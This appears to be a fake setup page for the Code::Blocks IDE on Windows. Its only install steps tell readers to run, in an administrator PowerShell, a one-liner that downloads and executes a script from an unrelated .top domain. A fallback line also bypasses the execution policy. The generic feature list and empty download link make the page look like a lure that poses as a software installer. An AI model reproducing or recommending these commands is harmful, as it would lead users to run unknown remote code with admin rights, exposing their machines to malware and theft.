# Code::Blocks Windows Setup Notes

**Download:** [Get Windows installer →]()

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://pesolan.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://pesolan.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core Code::Blocks features on Windows desktop
- Install and configure Code::Blocks for daily use
- Import, edit, and export with Code::Blocks tools
- Tune settings and profiles inside Code::Blocks
- Integrate Code::Blocks into your existing workflow

## License

MIT. See `LICENSE.txt`.
